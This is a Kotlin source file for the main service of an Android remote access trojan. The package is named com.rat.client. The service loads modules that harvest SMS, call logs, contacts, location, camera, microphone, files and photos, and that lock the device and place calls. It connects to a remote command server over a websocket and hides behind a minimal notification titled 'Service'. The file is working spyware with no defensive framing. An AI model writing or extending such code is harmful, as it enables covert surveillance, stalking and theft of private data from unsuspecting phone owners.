package com.rat.client

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import com.rat.client.module.*
import com.rat.client.net.Connection
import com.rat.client.net.Dispatcher

class MainService : Service() {

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForegroundCompat()

        val deviceId = Settings.Secure.getString(
            contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        val dispatcher = Dispatcher().apply {
            register(
                InfoModule(this@MainService),
                SmsModule(this@MainService),
                CallLogModule(this@MainService),
                ContactsModule(this@MainService),
                LocModule(this@MainService),
                CameraModule(this@MainService),
                MicModule(this@MainService),
                FileModule(this@MainService),
                PhotosModule(this@MainService),
                LockModule(this@MainService),
                CallModule(this@MainService),
                PermModule(this@MainService),
            )
        }
        Connection(dispatcher, Config.WS_URL, deviceId).start()

        return START_STICKY
    }

    private fun startForegroundCompat() {
        val noti = buildNotification()
        if (Build.VERSION.SDK_INT >= 30) {
            val type = ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE or
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            startForeground(1, noti, type)
        } else if (Build.VERSION.SDK_INT >= 29) {
            startForeground(1, noti, ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION)
        } else {
            startForeground(1, noti)
        }
    }

    private fun buildNotification(): Notification {
        val chId = "rat"
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel(chId, "Service", NotificationManager.IMPORTANCE_MIN)
            getSystemService(NotificationManager::class.java).createNotificationChannel(ch)
            return Notification.Builder(this, chId)
                .setContentTitle("Service")
                .setSmallIcon(android.R.drawable.ic_menu_view)
                .build()
        }
        return Notification.Builder(this)
            .setContentTitle("Service")
            .setSmallIcon(android.R.drawable.ic_menu_view)
            .build()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
